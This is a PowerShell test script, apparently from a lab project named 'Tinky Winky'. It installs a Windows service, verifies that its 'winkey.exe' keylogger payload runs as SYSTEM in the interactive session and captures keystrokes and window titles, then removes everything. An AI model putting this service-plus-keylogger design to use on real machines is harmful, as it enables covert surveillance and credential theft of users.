# Mandatory-part validation for Tinky Winky.
#
#   powershell -ExecutionPolicy Bypass -File docs\scripts\validate-mandatory.ps1
#
# Installs the service, proves the SYSTEM payload and keystroke capture, then
# removes everything. Relaunches itself elevated (UAC prompt).
# Use -Keep to leave the test folder and logs behind.

param([switch]$Keep)

$ErrorActionPreference = 'Continue'
. (Join-Path $PSScriptRoot 'common.ps1')

Assert-Elevated -Keep:$Keep
Assert-Build

try {
    Initialize-Lab
    Write-TinkyIni
    Clear-TinkyLog

    # --- install -----------------------------------------------------------
    & $script:SvcPath install | Out-Null
    Check (Test-ServiceInstalled) 'install registers service tinky'

    $query = sc.exe query tinky 2>&1 | Out-String
    Check ($query -match 'STOPPED') 'service is installed stopped'
    Check ($query -match 'WIN32_OWN_PROCESS') 'service type is own process'

    # --- start and status --------------------------------------------------
    $started = Start-TinkyService
    Check $started 'start launches the payload'

    $status = & $script:SvcPath status 2>&1 | Out-String
    Check ($status -match 'RUNNING') 'status reports RUNNING'
    Check ($status -match 'payload: winkey.exe pid') 'status reports the payload pid'
    Check ($status -match 'start type: AUTO') 'status reports the start type'

    Check ((Get-SvcLog) -match 'payload started') 'svc.log records the launch'

    # --- SYSTEM token ------------------------------------------------------
    $process = Get-CimInstance Win32_Process -Filter "Name='winkey.exe'" -ErrorAction SilentlyContinue
    Check ($process -ne $null) 'keylogger process exists'

    if ($process) {
        $owner = Invoke-CimMethod -InputObject $process -MethodName GetOwner
        Check ($owner.User -eq 'SYSTEM' -and $owner.Domain -eq 'NT AUTHORITY') `
            'payload runs as SYSTEM' ($owner.Domain + '\' + $owner.User)
        $console = (Get-Process winkey).SessionId
        Check ($console -ne 0) 'payload runs in the interactive session' ('session ' + $console)
    }

    # --- keystroke capture -------------------------------------------------
    $focused = Start-TestWindow
    if ($focused) {
        Clear-TinkyLog
        Type-Text "hello`n"
        Start-Sleep -Milliseconds 2500

        $log = Get-TinkyLog
        $header = (($log -split "`r?`n") | Select-Object -First 1)
        Check ($log -match 'hello\[ENTER\]') 'keystroke block captured' $header
        Check ($log -match 'powershell\.exe') 'foreground process recorded'
        Check ($log -match "\[[^\]]+\] - '") 'timestamp and title header present'
    } else {
        Check $false 'test window becomes the foreground window' 'could not activate an interactive window'
        Check $false 'keystroke block captured' 'skipped: no foreground window'
        Check $false 'foreground process recorded' 'skipped: no foreground window'
        Check $false 'timestamp and title header present' 'skipped: no foreground window'
    }

    # --- single instance ---------------------------------------------------
    $second = Start-Process (Join-Path $script:TestDir 'winkey.exe') -PassThru
    Start-Sleep -Seconds 2
    $count = @(Get-Process winkey -ErrorAction SilentlyContinue).Count
    Check ($second.HasExited -and $count -eq 1) 'a second keylogger exits immediately' ('count ' + $count)

    # --- stop / delete -----------------------------------------------------
    & $script:SvcPath stop | Out-Null
    Start-Sleep -Seconds 2
    Check (@(Get-Process winkey -ErrorAction SilentlyContinue).Count -eq 0) 'stop kills the payload'

    & $script:SvcPath delete | Out-Null
    Start-Sleep -Seconds 1
    $after = sc.exe query tinky 2>&1 | Out-String
    Check ($after -match '1060') 'delete unregisters the service'
    Check (@(Get-Process winkey -ErrorAction SilentlyContinue).Count -eq 0) 'no keylogger remains after delete'
} catch {
    Check $false 'HARNESS' $_.Exception.Message
} finally {
    Cleanup-Lab -Keep:$Keep
}

Complete-Report
